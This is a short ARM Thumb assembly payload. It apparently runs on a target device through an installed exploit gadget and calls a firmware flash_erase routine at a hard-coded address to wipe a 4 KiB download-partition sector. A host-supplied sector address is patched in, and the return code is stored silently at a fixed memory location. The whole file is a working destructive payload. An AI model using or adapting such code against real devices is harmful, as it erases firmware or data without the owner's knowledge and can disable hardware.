.syntax unified
.thumb
.thumb_func
.global _start

/* Erase one 4 KiB download-partition sector, Thumb entry.  The host
 * appends a u32 sector address (the builder patches the header offset).
 * Calls flash_erase(addr, 4096) at 0xCCA6D and stores the return code
 * at 0x405E14.  Silent; the gadget stays installed. */
_start:
    push    {r4, r5, r6, r7, lr}
    adds    r4, r3, #0             /* r4 = value pointer             */
    adds    r4, #0                 /* patched: header offset         */
    ldr     r0, [r4]                /* sector address                 */
    movs    r1, #0x10
    lsls    r1, r1, #8              /* 4096                           */
    movs    r5, #0x0C
    lsls    r5, r5, #8
    adds    r5, #0xCA
    lsls    r5, r5, #8
    adds    r5, #0x6D               /* r5 = 0x00CCA6D                 */
    blx     r5                      /* flash_erase(addr, 4096)        */
    movs    r4, #0x40
    lsls    r4, r4, #8
    adds    r4, #0x5E
    lsls    r4, r4, #8
    adds    r4, #0x14               /* r4 = 0x00405E14                */
    str     r0, [r4]                /* marker[4:8] = return code      */
    pop     {r4, r5, r6, r7, pc}
hdr:
    /* Host appends: u32 sector address. */
